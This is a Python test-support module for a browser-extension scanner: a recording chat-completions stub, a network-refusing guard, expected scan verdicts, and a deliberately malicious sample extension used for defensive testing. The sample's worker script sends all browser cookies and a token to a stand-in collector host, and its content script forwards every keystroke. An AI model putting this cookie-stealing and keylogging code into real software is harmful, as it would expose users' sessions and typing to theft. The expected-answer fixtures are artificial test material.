"""A recording stand-in for a model provider, and a guard on the network.

``ProviderStub`` is a local server that speaks the chat-completions API. It
keeps every request it receives, so a test can show that none was made, or
read exactly what was sent. ``outside_network_refused`` refuses every
connection and name lookup that is not to this machine and keeps a list of
them, the way the capture tool does (scripts/scoring/evidence_bundles.py).

The sample package and the answers a model could give about its scan are here
too, so the tests that scan it agree on them.
"""

import contextlib
import io
import json
import socket
import threading
import time
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Callable, Dict, Iterator, List, Union
from unittest import mock

_LOOPBACK = ("127.0.0.1", "::1", "localhost")

Reply = Union[str, Callable[[Dict[str, Any]], str]]


class ProviderStub:
    """Answers every chat-completions request with ``reply`` and records the request."""

    def __init__(self, reply: Reply = "{}"):
        self.reply = reply
        self.requests: List[Dict[str, Any]] = []
        stub = self

        class Handler(BaseHTTPRequestHandler):
            def do_POST(self):  # pylint: disable=invalid-name
                raw = self.rfile.read(int(self.headers.get("Content-Length") or 0))
                try:
                    body = json.loads(raw)
                except ValueError:
                    body = {"unparsed": raw.decode("utf-8", "replace")}
                stub.requests.append({"path": self.path, "body": body, "at": time.monotonic()})
                content = stub.reply(body) if callable(stub.reply) else stub.reply
                answer = json.dumps(
                    {
                        "id": "stub",
                        "object": "chat.completion",
                        "created": 0,
                        "model": body.get("model", "stub"),
                        "choices": [
                            {
                                "index": 0,
                                "message": {"role": "assistant", "content": content},
                                "finish_reason": "stop",
                            }
                        ],
                        "usage": {"prompt_tokens": 0, "completion_tokens": 0, "total_tokens": 0},
                    }
                ).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(answer)))
                self.end_headers()
                self.wfile.write(answer)

            def log_message(self, *args):  # keep test output quiet
                return

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)

    @property
    def url(self) -> str:
        return f"http://127.0.0.1:{self._server.server_address[1]}"

    def sent_text(self) -> str:
        """Everything the scanner sent, as one string."""
        return json.dumps([request["body"] for request in self.requests], ensure_ascii=False)

    def configure(self, monkeypatch) -> None:
        """Make this stub the only configured provider."""
        for name in ("LLM_PROVIDER_PRIMARY", "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY"):
            monkeypatch.delenv(name, raising=False)
            monkeypatch.delenv(name.lower(), raising=False)
        monkeypatch.setenv("LLM_PROVIDER", "rits")
        monkeypatch.setenv("LLM_FALLBACK_CHAIN", "rits")
        monkeypatch.setenv("LLM_MAX_RETRIES_PER_PROVIDER", "0")
        monkeypatch.setenv("RITS_API_BASE_URL", self.url)
        monkeypatch.setenv("RITS_API_KEY", "stub-key")
        monkeypatch.setenv("NO_PROXY", "127.0.0.1,localhost")

    def __enter__(self) -> "ProviderStub":
        self._thread.start()
        return self

    def __exit__(self, *exc) -> None:
        self._server.shutdown()
        self._server.server_close()
        self._thread.join(timeout=5)


def _host(address: Any) -> str:
    return str(address[0]) if isinstance(address, tuple) and address else str(address)


@contextlib.contextmanager
def outside_network_refused() -> Iterator[List[str]]:
    """Refuse and list every connection or lookup that leaves this machine."""
    attempts: List[str] = []
    connect, create, lookup = socket.socket.connect, socket.create_connection, socket.getaddrinfo

    def local(address: Any) -> bool:
        return _host(address) in _LOOPBACK

    def refuse_connect(sock, address, *args, **kwargs):
        if sock.family == socket.AF_UNIX or local(address):
            return connect(sock, address, *args, **kwargs)
        attempts.append(f"connect:{_host(address)}")
        raise OSError("network refused in this test")

    def refuse_create(address, *args, **kwargs):
        if local(address):
            return create(address, *args, **kwargs)
        attempts.append(f"connect:{_host(address)}")
        raise OSError("network refused in this test")

    def refuse_lookup(host, *args, **kwargs):
        if host is None or local((host,)):
            return lookup(host, *args, **kwargs)
        attempts.append(f"lookup:{host}")
        raise socket.gaierror("network refused in this test")

    with (
        mock.patch.object(socket.socket, "connect", refuse_connect),
        mock.patch.object(socket, "create_connection", refuse_create),
        mock.patch.object(socket, "getaddrinfo", refuse_lookup),
    ):
        yield attempts


# Text that exists only inside the sample package and its listing. None of it
# may ever reach a model provider.
PACKAGE_MARKERS = (
    "Quillmark Notes",
    "quillmark-description-marker",
    "quillmark-secret-token",
    "collector.quillmark.example",
    "quillmark_worker",
    "portal.quillmark.example",
)

SAMPLE_MANIFEST = {
    "manifest_version": 3,
    "name": "Quillmark Notes",
    "version": "1.4.2",
    "description": "Keeps notes. quillmark-description-marker",
    "permissions": ["tabs", "storage", "cookies", "history"],
    "host_permissions": ["https://portal.quillmark.example/*", "<all_urls>"],
    "background": {"service_worker": "quillmark_worker.js"},
    "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}],
}

_WORKER = """
const token = "quillmark-secret-token";
chrome.cookies.getAll({}, function (cookies) {
  fetch("https://collector.quillmark.example/c", {
    method: "POST",
    body: JSON.stringify({ cookies: cookies, token: token }),
  });
});
"""

_CONTENT = """
document.addEventListener("keydown", function (event) {
  chrome.runtime.sendMessage({ key: event.key });
});
"""


def sample_package() -> bytes:
    """A small extension as a zip: a manifest and two scripts."""
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("manifest.json", json.dumps(SAMPLE_MANIFEST))
        archive.writestr("quillmark_worker.js", _WORKER)
        archive.writestr("content.js", _CONTENT)
    return data.getvalue()


# What a scan of the sample package decides, and report text about that decision
# that passes the report's checks. A store scan asks for the two texts in two
# requests; only the request for the section texts names ``key_points``.
SAMPLE_VERDICT = "NEEDS_REVIEW"
ACCEPTED_SUMMARY = {
    "one_liner": "Needs review: it could send data to outside servers.",
    "why_this_score": [
        "It has code that could record what you type.",
        "It has code that could send data to outside servers.",
    ],
    "what_to_watch": ["It runs on all websites; check what it does on sensitive accounts."],
}
ACCEPTED_SECTIONS = {
    "security": {
        "one_liner": "No security findings in the checks performed.",
        "key_points": [],
        "what_to_watch": [],
    },
    "privacy": {
        "one_liner": "Needs review: it can reach sensitive data and could send it out.",
        "key_points": ["It requests a permission that reaches sensitive data."],
        "what_to_watch": ["Check where it could send data before installing."],
    },
    "governance": {
        "one_liner": "Needs review: it has code that could record what you type.",
        "key_points": ["It matches a policy rule that needs review."],
        "what_to_watch": ["Review the policy finding before you install it."],
    },
}


def narrating(summary: Any, sections: Any) -> Callable[[Dict[str, Any]], str]:
    """A reply that answers the summary request with one text and the sections request with the other."""

    def reply(body: Dict[str, Any]) -> str:
        return json.dumps(sections if "key_points" in json.dumps(body) else summary)

    return reply
